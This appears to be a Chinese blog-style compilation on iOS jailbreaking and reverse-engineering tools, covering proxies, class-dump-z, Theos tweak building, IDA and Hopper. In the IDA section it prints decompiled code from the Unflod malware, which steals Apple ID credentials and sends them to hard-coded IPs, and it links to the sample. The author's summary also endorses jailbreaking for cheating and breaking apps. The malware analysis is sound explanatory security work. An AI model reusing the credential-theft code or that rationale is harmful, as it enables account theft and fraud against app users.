![扫码_搜索联合传播样式-标准色版](/Users/nineriver/Downloads/线下物料素材/搜一搜公众号推广物料图片-png/扫码_搜索联合传播样式-标准色版.png)

引：为啥子要搞这个东西，就是网上看各种文章，然后到处抄抄总结总结。本文只是旁门左道，真的想去好好学习IOS安全的话建议去买几本书细致学习。

## 一、简介

### 1.1.介绍

**iOS越狱**（英语：**iOS Jailbreaking**）是获取[[iOS设备](https://zh.wikipedia.org/wiki/IOS%E8%AE%BE%E5%A4%87%E5%88%97%E8%A1%A8)](https://zh.wikipedia.org/wiki/IOS设备列表)的[[Root权限](https://zh.wikipedia.org/wiki/%E8%B6%85%E7%BA%A7%E7%94%A8%E6%88%B7)](https://zh.wikipedia.org/wiki/超级用户)的技术手段。iOS系统的Root用户对除Apple特定私有进程之外的其他进程不开放，使用Root用户运行的进程在[[进程树](https://zh.wikipedia.org/wiki/%E8%BF%9B%E7%A8%8B%E6%A0%91)](https://zh.wikipedia.org/wiki/进程树)中的PID为0。程序员在iOS中挖掘出一些可以将进程提权至PID0的漏洞（例如Task For PID0）。利用Root用户运行的进程意味着可以任意读取设备其中的APFS[[分区表](https://zh.wikipedia.org/wiki/%E5%88%86%E5%8C%BA%E8%A1%A8)](https://zh.wikipedia.org/wiki/分区表)和内核缓存地址，拥有一个用户可以随意控制的PID0进程还不能称之为一个完整的越狱。之后还需要利用Bypass（旁路）手段绕过Apple在iOS系统中设置的其他安全防护措施，将APFS或HFS+文件系统中的ROOTFS分区重新挂载（Remount）为可读写（R/W），从而达到添加二进制文件和守护进程的目的。通常大众用户认为能够正常使用Cydia才能被称为越狱，但其实这种说法是不正确的。但通过此软件可以完成越狱前不可能进行的动作，例如安装[[App Store](https://zh.wikipedia.org/wiki/App_Store_(iOS))](https://zh.wikipedia.org/wiki/App_Store_(iOS))以外未经过签名的应用、修改[[SpringBoard](https://zh.wikipedia.org/wiki/SpringBoard)](https://zh.wikipedia.org/wiki/SpringBoard)、运行[[Shell](https://zh.wikipedia.org/wiki/Shell)](https://zh.wikipedia.org/wiki/Shell)程序、使有运营商锁的设备利用卡贴解锁后通过替换配置文件形式实现本地化（例如“去除+86”，解锁FaceTime功能）。[[1\]](https://zh.wikipedia.org/wiki/越獄_(iOS)#cite_note-1)

越狱软件分发商店[Cydia](https://zh.wikipedia.org/wiki/Cydia)的创始人Jay Freeman在2010年10月估计，全球大概有10%的iPhone曾进行过越狱[[2\]](https://zh.wikipedia.org/wiki/越獄_(iOS)#cite_note-2)。当iOS设备越狱后，用户可对系统进行编辑或是运行不被苹果公司所验证的软件

以上引用维基百科

本着反正也不会写完这篇文章的态度，饼画多大跟我也没啥关系。

### 1.2.越狱种类

目前对越狱的完美程度，业界开发人员给出了四个类别[[3\]](https://zh.wikipedia.org/wiki/越獄_(iOS)#cite_note-3)[[4\]](https://zh.wikipedia.org/wiki/越獄_(iOS)#cite_note-4)：

- **不完美越狱**（Tethered Jailbreak），指的是，当处于此状态的iOS设备开机重启后，之前进行的越狱程序就会失效，用户将失去Root权限，需要将设备连接电脑来使用（如特定版本下的红雪（redsn0w））等越狱软件进行引导开机以后，才可再次使用越狱程序。否则设备将无法正常引导。

- **完美越狱**（Untethered Jailbreak），指设备在进行重启后，越狱状态仍被完整保留。

- **半不完美越狱**（Semi-tethered Jailbreak），指设备在重启后，将丢失越狱状态，并恢复成未越狱状态。如果想要恢复越狱环境，必须连接计算机并在越狱工具的引导下启动来恢复越狱状态。

- **半完美越狱**（Semi-untethered Jailbreak），指设备在重启后，将丢失越狱状态；而若想要再恢复越狱环境，只需在设备上进行某些操作即可恢复越狱。

以上引用维基百科。

基本目前的都是不完美越狱、半不完美越狱。

### 1.3.小结

为什么要越狱？为了玩游戏开挂，你能够在异性面前装*。为了能够刷一些小程序积分。为了能破坏人家APP。为了能够破坏公平性。这理由还不够么？

对于越狱工具的选取，请参考维基百科。https://zh.wikipedia.org/wiki/%E8%B6%8A%E7%8D%84_(iOS) 少看国内某百科。

目前本人使用的越狱工具checkra1n可以越狱的设备请看下图。水子哥贡献。

![IMG_049[1]](https://zh.wikipedia.org/wiki/%E8%B6%8A%E7%8D%84_(iOS)#cite_note-1)(/Users/nineriver/Desktop/IOS/IMG_0491.JPG)

## 二、OSx上安装的工具

为什么是OSx上的工具，因为我没有Win。

### 2.1 网络流量分析类

#### 2.1.1 Burp suite

Burp或Burp Suite（饱嗝套装）是一个用于测试网络应用程序安全性的图形化工具。该工具使用[Java](https://zh.wikipedia.org/wiki/Java)编写，由PortSwigger Web Security开发。

该工具有三个版本。可以免费下载的社区版、专业版和试用后可以购买的企业版。社区版大大减少了功能。它是为网络应用程序安全检查提供全面解决方案而开发的。除了[代理服务器](https://zh.wikipedia.org/wiki/代理服务器)、Scanner和Intruder等基本功能外，该工具还包含更高级的选项，如Spider、Repeater、Decoder、Comparer、Extender和Sequencer。

Burp suite背后的公司还开发了一个移动应用程序，其中包含与iOS8及更高版本兼容的类似工具。PortSwigger由网络安全领域的领先专家Dafydd Stuttard于2004年创建。[[1\]](https://zh.wikipedia.org/wiki/Burp_suite#cite_note-1)

![image-20221010192353266](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010192353266.png)

#### 2.1.2 Charles

Charles是Mac下常用的对网络流量进行分析的工具，类似于Windows下的[Fiddler](http://www.telerik.com/fiddler)。在开发iOS程序的时候，往往需要调试客户端和服务器的API接口，这个时候就可以用Charles，Charles能够拦截SSL请求、模拟慢速网络、支持修改网络请求包并多次发送、能够篡改Request和Response等强大的功能。下面介绍安装和使用方法。

![image-20221010195342569](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010195342569.png)

#### 2.1.3 Fiddler Everywhere

准备好使用适用于 Windows、macOS 和 Linux 的终极调试工具开始您的旅程。
Fiddler Everywhere 是一个易于使用的 Web 调试代理，可以节省您的时间，因为我们提供了一种强大
而直接的方法来处理网络流量。 

![fiddler_everywhere](https://www.telerik.com/sfimages/default-source/productsimages/fiddler/scr-2x.png?Status=Temp&sfvrsn=16601a60_0)



### 2.2 数据库管理/连接工具

#### 2.2.1 SQLite Database Browser

SQLite，是一款轻型的数据库，是遵守ACID的关联式数据库管理系统，它的设计目标是嵌入式的，iOS 和 Android都支持。

如果有很多数据要存在本地，保存在SQLite数据库是一个很常见的做法，很多iOS应用都是这样做的。

在iOS逆向工程中，有时候需要把iOS设备中的SQLite数据库文件拷贝到Mac上，然后用工具打开，常用的有 SQLite Database Browser和SQLiteManager。

![image-20221010194613702](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010194613702.png)

#### 2.2.2 Navicat Premium

Navicat premium是一款数据库管理工具,是一个可多重连线资料库的管理工具，它可以让你以单一程式同时连线到 MySQL、SQLite、Oracle、MariaDB、Mssql、及PostgreSQL 资料库，让管理不同类型的资料库更加的方便。

![image-20221010195838293](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010195838293.png)



### 2.3 文件类信息

#### 2.3.1 爱思助手

爱思助手是一款专业的苹果刷机助手、苹果越狱助手。免费为苹果用户提供百万正版苹果软件、热门游戏、铃声、高清壁纸，免 AppIe ID 高速一键下载。备份数据、管理文件、照片、视频、通讯录等，一键清理机身内存，是一款集多功能于一身，简单易用的苹果设备管理工具，支持iPhone11系列及以下苹果机型一键刷机越狱的工具。支持iOS5.1.1-13.5一键越狱；增加支持[闪退](https://baike.baidu.com/item/闪退/7810504)修复，增加海量正版资源，不越狱也能安装。

爱思助手是首款集一键查询shsh、一键备份shsh、[一键刷机](https://baike.baidu.com/item/一键刷机/9747153)、一键越狱、一键验机功能于一身的强大利器，你只需轻轻地按下一个按钮便可以完成查询shsh、备份shsh、刷机和越狱，真正做到全自动一键式刷机越狱。

![image-20221010205109680](/Users/nineriver/Library/Application Support/typora-user-images/image-20221010205109680.png)



#### 2.3.2 class-dump-z

class dump是一个命令行工具，它可以dummp出破解之后的iOS二进制文件的头文件信息（后面我们会介绍破解iOS应用的工具Clutch, 这个工具需要安装在iOS设备上，所以放在下一章介绍）。

这些信息与 otool -ov 命令提供的信息是一样的，但它更紧凑，更易读。

##### 为什么要使用class-dump

你可以看到闭源应用程序，框架(framework)和软件包(bundle)的头文件，了解它内部是如何设计的。

##### 下载与安装

可以从这里https://code.google.com/archive/p/networkpx/wikis/class_dump_z.wiki下载。

执行如下命令解压文件并把可执行程序拷贝到/usr/bin目录：

> - **tar -zxvf class-dump-z_0.2a.tar.gz**
> - **sudo cp mac_x86/class-dump-z /usr/bin/**

如下图所示：

![img](https://farm3.staticflickr.com/2940/14096714130_da7874626e_c.jpg)

现在，在命令行输入class-dump-z，你可以得到如下的提示信息：

```
ZPs-MBP:class-dump-z admin$ class-dump-z

Usage: class-dump-z [<options>] <filename>

where options are:

  Analysis:
    -p         Convert undeclared getters and setters into properties (propertize).
    -h proto   Hide methods which already appears in an adopted protocol.
    -h super   Hide inherited methods.
    -y <root>  Choose the sysroot. Default to the path of latest iPhoneOS SDK, or /.
    -u <arch>  Choose a specific architecture in a fat binary (e.g. armv6, armv7, etc.)

  Formatting:
    -a         Print ivar offsets
    -A         Print implementation VM addresses.
    -k         Show additional comments.
    -k -k      Show even more comments.
    -R         Show pointer declarations as int *a instead of int* a.
    -N         Keep the raw struct names (e.g. do no replace __CFArray* with CFArrayRef).
    -b         Put a space after the +/- sign (i.e. + (void)... instead of +(void)...).
    -i <file>  Read and update signature hints file.

  Filtering:
    -C <regex> Only display types with (original) name matching the RegExp (in PCRE syntax).
    -f <regex> Only display methods with (original) name matching the RegExp.
    -g         Display exported classes only.
    -X <list>  Ignore all types (except categories) with a prefix in the comma-separated list.
    -h cats    Hide categories.
    -h dogs    Hide protocols.

  Sorting:
    -S         Sort types in alphabetical order.
    -s         Sort methods in alphabetical order.
    -z         Sort methods alphabetically but put class methods and -init... first.

  Output:
    -H         Separate into header files
    -o <dir>   Put header files into this directory instead of current directory.
```

上面的-H 命令可以把头文件信息放到各自的文件中，-o 后面可以指定一个存放头文件的目录。

我们用这两个命令来到处应用的头文件信息。

> - class-dump-z -H AppName/Payload/AppName.app/AppName -o storeheaders

再一次提醒一下，这里的应用是用Clutch破解之后的，如果直接用class-dump-z dump从App Store下载的二进制文件，只能得到加密后的信息。

下一章 **iOS设备上的工具** 会详细介绍Clutch的用法

##### 获得iOS应用程序的类信息

可以看看这个文章https://blog.csdn.net/Roenfun/article/details/41121155。

##### 小结

本文简要介绍了class-dump-z的作用，下载、安装和具体用法。



### 2.4 越狱开发框架

#### 2.4.1 Theos

开发越狱程序和日常开发的iOS程序很相似，不过，越狱程序能做更强大的事情。你的设备越狱之后，你就能够hook进Apple提供的几乎所有的class，来控制iPhone/iPad的功能。

@DHowett的[Theos](http://iphonedevwiki.net/index.php/Theos/Getting_Started)大幅简化了编写越狱程序的流程。DHowett介绍了如何再Mac和Linux上开发iOS越狱程序，本文将只介绍如何在Mac上开发。

本文将一步步介绍写越狱程序需要的工具，在这个过程中介绍Theos的用法和功能。

##### 越狱程序开发需要安装的工具

###### 第1步 安装iOS SDK

从http://developer.apple.com/devcenter/ios/index.action去下载安装最新的Xcode，里面自带有最新的iOS SDK。

###### 第2步 设置环境变量

建议把theos安装在/opt/theos， 打开命令行然后输入

```
export THEOS=/opt/theos
```

通过在命令行执行 echo $THEOS可以看到这个变量是否正确设置。如果是这样设置，每次你打开命令行都需要重新设置一下，你也可以编辑/etc/profile文件，把上面那一行添加进去，这样不用每次打开命令行都重新设置一次。

###### 第3步 安装Theos

在命令行中输入：

```
svn co http://svn.howett.net/svn/theos/trunk $THEOS
```

会把theos下载到Step2所设置的目录中，会提示你输入admin的密码。

###### 第4步:下载ldid

ldid的作用是模拟给iPhone签名的流程，使得你能够在真实的设备上安装越狱的apps/hacks。

你可以在很多地方都找得到这个tool，不过DHowett在他的dropbox中给大家存了一份。

通过下面的命令下载：

```
curl -s http://dl.dropbox.com/u/3157793/ldid > ~/Desktop/ldid
chmod +x ~/Desktop/ldid
mv ~/Desktop/ldid $THEOS/bin/ldid
```

先是下载到桌面，然后改执行权限，然后移动到指定目录。

你可以尝试下看看直接下载是否ok：

```
curl -s http://dl.dropbox.com/u/3157793/ldid > $THEOS/bin/ldid; chmod +x $THEOS/bin/ldid
```

由于伟大的墙，下载这个你需要自备梯子。

注：我把这个工具下载下来放到了http://pan.baidu.com/s/1kTHoIGZ，也可以从这里下载，然后给它添加执行权限（chmod +x ldid）并移动到$THEOS/bin/这个目录下。

###### 第5步:安装dkpg

dpkg能够把你的app打包成Debian Package,可以分发的[Cydia](https://zh.wikipedia.org/wiki/Cydia)的存储目录中。

在命令行下执行

```
brew install dpkg.
```

也可以用另一个工具[Cakebrew](https://www.cakebrew.com/)来安装dpkg。

###### 第6步：创建新项目

theos使用一个叫做nic(new instance tool)的工具来创建新的工程。执行下面的命令：

```
$THEOS/bin/nic.pl
```

就可以开始创建。下面是一个创建jailbroken 应用程序的例子：

```
author$ $THEOS/bin/nic.pl
NIC 1.0 - New Instance Creator
——————————
  [1.] iphone/application
  [2.] iphone/library
  [3.] iphone/preference_bundle
  [4.] iphone/tool
  [5.] iphone/tweak
Choose a Template (required): 1
Project Name (required): firstdemo
Package Name [com.yourcompany.firstdemo]: 
Author/Maintainer Name [Author Name]: 
Instantiating iphone/application in firstdemo/…
Done.
```

简单这样的命令，就创建了一个基本的越狱程序firtdemo,它除了常规的文件外，还包含了Makefile，以及control文件（当在Cydia中时，显示的关于程序的信息）。

###### 构建和部署

下面将介绍如何创建一个jailbroken app/tweak/hack的工具，然后编译和上传到设备的方法。

下面是一个创建jailbroken 应用程序的例子：

```
author$ $THEOS/bin/nic.pl
NIC 1.0 - New Instance Creator
——————————
  [1.] iphone/application
  [2.] iphone/library
  [3.] iphone/preference_bundle
  [4.] iphone/tool
  [5.] iphone/tweak
Choose a Template (required): 1
Project Name (required): firstdemo
Package Name [com.yourcompany.firstdemo]: 
Author/Maintainer Name [Author Name]: 
Instantiating iphone/application in firstdemo/…
Done.
```

这将会创建一个新的目录firstdemo，并且有以下文件。

1. control: 包含applicaton/tweak的信息，当你从Cydia安装时，你可以看到这些信息，包括名字，作者，版本，等等。
2. main.m，这个不用多说。
3. [applicationName]Application.mm:appdelegate文件。
4. Makefile：包含必要的编译命令
5. Resources：包含info.plist文件等
6. RootViewController.h/mm



###### **Makefile**

这里重点介绍下：

```
include theos/makefiles/common.mk  
APPLICATION_NAME = firstdemo  
[applicationName]_FILES = main.m firstdemoApplication.mm RootViewController.mm  
[applicationName]_FRAMEWORKS = UIKit Foundation QuartzCore AudioToolbox CoreGraphics
```

###### **设置环境变量**

打开命令行然后输入

```
export THEOS=/opt/theos/
export SDKVERSION=7.1
export THEOS_DEVICE_IP=xxx.xxx.xxx.xxx
```

第二行定义你当前的SDK版本，我本机装的是7.1，最后一行定义你的设备的ip地址。

###### **构建工程**

**第一个命令:make**

```
$ make
Making all for application firstdemo…
 Compiling main.m…
 Compiling firstdemoApplication.mm…
 Compiling RootViewController.mm…
 Linking application firstdemo…
 Stripping firstdemo…
 Signing firstdemo…
```

注意，如果出现如下的错误：

> libsubstrate.dylib, missing required architecture armv7 in file /Users/mcmillen/test/theos/lib/libsubstrate.dylib (2 slices)

解决方法：

下载[libsubstrate.dylib](http://pan.baidu.com/s/1o6ocwXk)，然后copy到/opt/theos/lib

**第二个命令：make package**

```
make package
Making all for application firstdemo…
make[[2]](https://zh.wikipedia.org/wiki/%E8%B6%8A%E7%8D%84_(iOS)#cite_note-2): Nothing to be done for ‘internal-application-compile’.
Making stage for application firstdemo…
 Copying resource directories into the application wrapper…
dpkg-deb: building package ‘com.yourcompany.firstdemo’ in ‘/Users/author/Desktop/firstdemo/com.yourcompany.firstdemo_0.0.1-1_iphoneos-arm.deb’.
```


**第三个命令：make install**

```
$ make package install
Making all for application firstdemo…
make[2]: Nothing to be done for `internal-application-compile’.
Making stage for application firstdemo…
 Copying resource directories into the application wrapper…
dpkg-deb: building package ‘com.yourcompany.firstdemo’ in ‘/Users/author/Desktop/firstdemo/com.yourcompany.firstdemo_0.0.1-1_iphoneos-arm.deb’.
...
[email protected]’s password: 
...
```

这个过程会提示你输入几次iphone或者ipad的密码。默认是:**alpine**.

[**make install报错解决方法**](http://stackoverflow.com/questions/21013325/dpkg-error-contains-ununderstood-data-member)

如果执行make install提示错误：

```
   make: *** [internal-install] Error 1
```

找到文件**$THEOS/makefiles/package/deb.mk**，把其中的

```
$(ECHO_NOTHING)COPYFILE_DISABLE=1 $(FAKEROOT) -r dpkg-deb -b "$(THEOS_STAGING_DIR)" "$(_THEOS_DEB_PACKAGE_FILENAME)" $(STDERR_NULL_REDIRECT)$(ECHO_END)
```

替换为：

```
$(ECHO_NOTHING)COPYFILE_DISABLE=1 $(FAKEROOT) -r dpkg-deb -Zgzip -b "$(THEOS_STAGING_DIR)" "$(_THEOS_DEB_PACKAGE_FILENAME)" $(STDERR_NULL_REDIRECT)$(ECHO_END)
```

然后再次执行make install就可以正常安装了。

###### 你的第一个Tweak程序

这一节将介绍如何给任意的Apple提供的方法打补丁。在这个demo中，我们将要hook Springboard的init方法，然后在iphone启动时显示一个UIAlertView。这个demo不是最酷的，但是这里所使用的方法和模式，可以用来给任何class的任何method打补丁。



###### **1 准备工作**

你首先还需要下载libsubstrate.dylib，然后copy到/opt/theos/lib

[下载libsubsrate.dylib](http://pan.baidu.com/s/1o6ocwXk)



###### **2 iOS 头文件**

很可能theos本身就自带了你所需要的头文件，但是，如果你编译程序的时候提示你头文件相关的问题，那你就需要准备相关的头文件了。

下载iphoneheader到/opt/theos/include：

```
git clone https://github.com/rpetrich/iphoneheaders.git
mv iphoneheaders/* theos/include/
```

上述操作之后截图如下：

![img](https://farm6.staticflickr.com/5472/14099596467_f0331fd067_c.jpg)

从OSX library中拷贝IOSurfaceAPI.h到theos/include/IOSurface目录下：

```
  cp /System/Library/Frameworks/IOSurface.framework/Headers/IOSurfaceAPI.h theos/include/IOSurface 
```

给IOSurfaceAPI.h打补丁，注释掉IOSurfaceCreateXPCObject 和IOSurfaceLookupFromXPCObject。

注释后的结果是：

```
/* This call lets you get an xpc_object_t that holds a reference to the IOSurface.
   Note: Any live XPC objects created from an IOSurfaceRef implicity increase the IOSurface's global use
   count by one until the object is destroyed. */

/*xpc_object_t IOSurfaceCreateXPCObject(IOSurfaceRef aSurface) XPC_RETURNS_RETAINED
    IOSFC_AVAILABLE_STARTING(__MAC_10_7, __IPHONE_NA);*/


/* This call lets you take an xpc_object_t created via IOSurfaceCreatePort() and recreate an IOSurfaceRef from it. */

/*IOSurfaceRef IOSurfaceLookupFromXPCObject(xpc_object_t xobj) CF_RETURNS_RETAINED
    IOSFC_AVAILABLE_STARTING(__MAC_10_7, __IPHONE_NA);
*/
```



###### **3 创建项目**

执行 $THEOS/bin/nic.pl

```
author$ $THEOS/bin/nic.pl
NIC 1.0 - New Instance Creator
——————————
  [1.] iphone/application
  [2.] iphone/library
  [3.] iphone/preference_bundle
  [4.] iphone/tool
  [5.] iphone/tweak
```

这里，需要选择5，如下：

```
NIC 1.0 - New Instance Creator
——————————
  [1.] iphone/application
  [2.] iphone/library
  [3.] iphone/preference_bundle
  [4.] iphone/tool
  [5.] iphone/tweak
Choose a Template (required): 5
Project Name (required): iossecurity 
Package Name [com.yourcompany.iossecurity]: 
Author/Maintainer Name [Ted]: 
MobileSubstrate Bundle filter [com.apple.springboard]: 
Instantiating iphone/tweak in iossecurity/…
Done.
```



###### **4 The Tweak File**

一旦你创建了项目，你会发现Theos生成了一个叫做Tweak.xm的文件，这是个特殊的文件，hook的相关代码就将写在这个文件。

默认的所有代码都是被注释起来的。

**%hook 和 %end**

```
%hook Springboard
// overwrite methods here
%end
```

%hook后面跟的是你要hook的类名称，以一个%end结尾。上面的代码说明我们会hook Springboard类里面的method。

**%orig**

当在一个method内部的时候，%orig会调用原来的方法（original method)。

你甚至可以给原来的method传递参数，例如：%orig(arg1,arg2)。如果你不调用%orig，原来的方法就绝对不会被调用。

所以，如果你hook了SpringBoard的init方法，但是没有调用%orig。那么你的iphone就将不可用，除非你通过ssh删除你的app。



###### 5 Hooking into Springboard

打开Tweak.xm，然后加上代码：

```
#import <SpringBoard/SpringBoard.h>

%hook SpringBoard

-(void)applicationDidFinishLaunching:(id)application {
%orig;

UIAlertView *alert = [[UIAlertView alloc] initWithTitle:@"Welcome" 
message:@"Welcome to your iOS Device Ted!" 
delegate:nil 
cancelButtonTitle:@"security.ios-wiki.com" otherButtonTitles:nil];

[alert show];
[alert release];

}

%end
```

首先，import头文件 Springboard.h，这可以让我们可以访问springboard。然后，我们告诉预处理器hook Springboard class。

这里覆盖的method是applicationDidFinishLaunching：方法，当Springboard启动时，就会被执行。注意我们调用了%orig。

最后，显示一个UIAlertView。



###### 6 添加Framework

如果你直接编译，，会得到如下的提示信息：

```
Tweak.xm: In function ‘objc_object* $_ungrouped$SpringBoard$init(SpringBoard*, objc_selector*)’:
Tweak.xm:6: error: declaration of ‘objc_object* self’ shadows a parameter
```

那是因为我们依靠UIKit framework来显示alert,所以需要在Makefile中加上如下一行：

```
iossecurity_FRAMEWORKS = UIKit
```

如下图：

![img](https://farm3.staticflickr.com/2915/14103523157_10629b88f0_z.jpg)



###### 7 Building, Packaging, Installing.

在前面的系列中介绍了如何编译，打包和安装，依次执行下面的命令即可。

**make, make package, make install**

![img](https://farm4.staticflickr.com/3776/14286732941_75c94f9091_b.jpg)

安装之后，你将看到这个：



###### 小结

本节我们简要介绍了Theos的安装与Tweak程序的开发以及安装流程，并给出了一个小例子，后面会对Tweak程序运行的原理进行详细的介绍。

------



### 2.5 逆向类

#### 2.5.1 IDA：强大的反汇编工具

[IDA](https://www.hex-rays.com/products/ida/index.shtml)是一个非常强大的反汇编和调试工具，支持Windows,Linux, Mac OS X平台，它支持太多的功能了，以至于其作者都不能在官方网站上对其进行详细的描述。

正式版本是需要收费的，正因为其功能强大，收费也非常贵。不过，它有试用版本可以下载，从[这](https://www.hex-rays.com/products/ida/support/download.shtml)找到[IDA demo download](https://www.hex-rays.com/products/ida/support/download_demo.shtml)，选择下载[IDA Demo 6.5 for Mac](http://out7.hex-rays.com/files/idademo65_mac.tgz)。

下载之后解压并运行，出现如下的示意图：

![img](https://farm4.staticflickr.com/3808/14099831478_1b120a64ea.jpg)

过几秒会马上提示是否同意IDA协议，点击"agree"：

![img](https://farm6.staticflickr.com/5592/14283147661_e59a264bf2_z.jpg)

然后会出现Quick Start，如下图：

![img](https://farm3.staticflickr.com/2926/14283147801_1141f5958b_z.jpg)

选择其中的“New”，然后根据提示选择你需要分析的文件，就可以体验IDA的功能了。

##### 使用IDA分析iOS恶意软件Unflod

tdvx在Reddit上发帖说：从上周起，他用Snapchat和Google Hangouts的使用经常遇到crash，经过排查，他发现是下面这个可疑文件导致的：

```
/Library/MobileSubstrate/DynamicLibraries/Unflod.dylib
```

这个恶意文件位于：/Library/MobileSubstrate/DynamicLibraries/Unflod.dylib或者framework.dylib。依赖于MobileSubstrate，只在越狱设备上起作用。

从http://deev.es/9xq1可以下载改恶意代码的样本，下载需谨慎操作。

下载到本地之后，用IDA打开，打开会出现如下图的提示，点击确定即可。

![img](https://farm3.staticflickr.com/2901/14306659623_638b0ab9dd_b.jpg)

如果你觉得默认的字体太小，可以选择Option中的字体，在最右边的Size这一列修改。如下图所示：

![img](https://farm4.staticflickr.com/3748/14263353696_1311933417_b.jpg)

其中一个API叫做replace_SSLWrite，如下图所示：

![img](https://farm6.staticflickr.com/5273/14099796869_0991dbbd2f_b.jpg) ![img](https://farm3.staticflickr.com/2903/14099916307_3ea5557be0_b.jpg)

使用IDA的插件F5一下，可以得到如下的代码：

```
｀int __fastcall replace_SSLWrite(int a1, char *a2, int a3, int a4)
 {
 ......

 if ( !findhead )
  {
    v19 = strstr(v22, "/WebObjects/MZFinance.woa/wa/authenticate HTTP/1.1");
    if ( v19 )
    {
      findhead = 1;
      strcpy(content, v22);
    }
  }
  if ( findhead == 1 )
  {
    v18 = strstr(v22, "<key>appleId</key>");
    v17 = strstr(v22, "<key>password</key>");
    if ( v18 )
    {
      if ( v17 )
      {
        strcat(content, v22);
        v16 = strstr(content, "</plist>");
        if ( v16 && v16 - content <= 2040 )
          v16[8] = 0;
        v14 = 0;
        v15 = socket(2, 1, 0);
        if ( v15 < 0 )
        {
          v24 = pSSLWrite(v23, v22, v21, v20);
          goto LABEL_20;
        }
        v13.sa_family = 2;
        *(_WORD *)&v13.sa_data[0] = 0xC61Eu;
        *(_DWORD *)&v13.sa_data[2] = inet_addr("23.88.10.4");
        if ( connect(v15, &v13, 0x10u) < 0 )
        {
          close(v15);
          v24 = pSSLWrite(v23, v22, v21, v20);
          goto LABEL_20;
        }
        v5 = v15;
        v6 = strlen(content);
        v14 = write(v5, content, v6);
        v11 = 0;
        close(v15);
        v12 = socket(2, 1, 0);
        if ( v12 < 0 )
        {
          v24 = pSSLWrite(v23, v22, v21, v20);
          goto LABEL_20;
        }
        v10.sa_family = 2;
        *(_WORD *)&v10.sa_data[0] = 0xC61Eu;
        *(_DWORD *)&v10.sa_data[2] = inet_addr("23.228.204.55");
        if ( connect(v12, &v10, 0x10u) < 0 )
        {
          close(v12);
          v24 = pSSLWrite(v23, v22, v21, v20);
          goto LABEL_20;
        }
        v7 = v12;
        v8 = strlen(content);
        v11 = write(v7, content, v8);
        close(v12);
        findhead = 2;
      }
    }
  }
  v24 = pSSLWrite(v23, v22, v21, v20);
LABEL_20:
  if ( __stack_chk_guard != v25 )
    __stack_chk_fail(__stack_chk_guard, v24, v25, v4);
  return v24;
}
```

这个恶意代码通过 Hook Security.framework的SSLWrite方法（Hook函数为replace_SSLWrite），截取Apple id和密码，然后把这些信息发送到IP为23.88.10.4、3.228.204.55，端口为7878的服务器。（端口为7878，也就是上面的0xC61Eu。注意，这里是big endian模式。所以，端口其实是0x1EC6,即7878。）

这个恶意软件被iPhone开发者证书签名。签名信息如下：

```
$ codesign -vvvv -d Unflod.dylib
Executable=./Unflod.dylib
Identifier=com.your.framework
Format=Mach-O thin (armv7)
CodeDirectory v=20100 size=227 flags=0x0(none) hashes=3+5 location=embedded
Hash type=sha1 size=20
CDHash=da792624675e82b3460b426f869fbe718abea3f9
Signature size=4322
Authority=iPhone Developer: WANG XIN (P5KFURM8M8)
Authority=Apple Worldwide Developer Relations Certification Authority
Authority=Apple Root CA
Signed Time=14 Feb 2014 04:32:58
Info.plist=not bound
Sealed Resources=none
Internal requirements count=2 size=484
```

需要注意的是，**这并不表示这个人就是这个事情的始作俑者**。这个人可能是假冒的，也可能是其证书被偷窃，也可能是真正涉及到这个事情，但是，我们没有办法知道，但是，苹果需要调查这个事情。

##### 解决方法

如果你的设备上有Unflod.dylib/framework.dylib这两个文件，把其删掉，然后重新设置Apple id和密码就可以了。

##### 关于IDA的F5

IDA 中有一个插件Hex-Rays.Decompiler，其快捷键是F5，该插件可以轻易的把IDA中的汇编代码转成C代码，如上面的replace_SSLWrite所示，即使没有一点汇编基础的人都可以反汇编了。这个功能太强大，大家就把使用这个插件把汇编转成C代码的过程叫做F5一下。

请注意，F5插件是需要花钱买的，上面转成的代码，是别人转的，使用今天下载的试用版本，是没有F5这个功能的，这也可以理解，否则很多人应该都没必要去花钱买正式版本了。

##### The IDA Pro book

它功能太强大，都可以写一本书专门来介绍它，事实上，确实存在这么一本书[The IDA Pro book, 2nd edition](http://idabook.com/index.html), 这本书有中文翻译[IDA Pro权威指南（第2版）](http://book.douban.com/subject/10463039/)

##### 小结

本节简要介绍了如何下载是使用IDA，更强大的功能需要渎职自己去探索，有兴趣的话可以找下文中提到的The IDA Pro book这本书读读，然后实践下。



#### 2.5.2 Hopper ：另外一款反汇编工具

Hopper，它有OS X和Linux版本，能够反汇编32/64位Mac，Linux，Windows和iOS可执行文件。

Hopper Disassembler v3 - Personal License版本在中国售价 ￥580.01相对于IDA来说相当便宜。

本文我们将使用是demo版本，可以从[这里](http://www.hopperapp.com/download.html)下载。

下载完成之后，解压安装。

##### 反汇编举例

我们编写一个demo，在ViewDidLoad中调用UIAlertView，代码如下：

```
- (void)viewDidLoad
{
    [super viewDidLoad];

    UIAlertView *alert =
    [[UIAlertView alloc] initWithTitle:@"Welcome"
                               message:@"Welcome to your iOS Device Ted!"
                              delegate:nil
                     cancelButtonTitle:@"security.ios-wiki.com"
                     otherButtonTitles:nil];

    [alert show];

}
```

![img](https://farm4.staticflickr.com/3806/14291712205_cdbb3921e7_c.jpg)

编译运行，使用[SimPholders](http://simpholders.com/)，点击其中的AlertDemo

![img](https://farm3.staticflickr.com/2904/14311893343_32bd112dc6.jpg)

会打开目录中选择AlertDemo右键，点击Show Package contents ![img](https://wizardforcel.gitbooks.io/ios-sec-wiki/content/chapter3/issue3-8.html)

然后用Hopper打开里面的可执行文件

![img](https://farm3.staticflickr.com/2915/14105079240_30cb2d2c2b_c.jpg)

可以看到ViewDidLoad中的汇编代码如下：

![img](https://farm4.staticflickr.com/3703/14105058508_299a79d055_b.jpg)

点击右上角箭头所指的图标，得到如下的伪代码：

![img](https://farm4.staticflickr.com/3786/14291190544_7b8ce5d823_b.jpg)

可以看到，用Hopper能够得到近似源码的伪代码。

```
function -[ViewController viewDidLoad] {
    _PIC_register_ = eax;
    var_44 = @"Welcome to your iOS Device Ted!";
    var_40 = @"security.ios-wiki.com";
    var_72 = arg_offset_x0;
    var_68 = arg_offset_x4;
    var_56 = var_72;
    var_60 = *0x3570;
    var_36 = @"Welcome";
    var_32 = &var_52;
    var_28 = 0x0;
    [[&var_56 super] viewDidLoad];
    eax = [UIAlertView alloc];
    var_52 = objc_msgSend(eax, *0x3558);
    [var_52 show];
    eax = objc_storeStrong(var_32, 0x0);
    return eax;
}
```

##### 小结

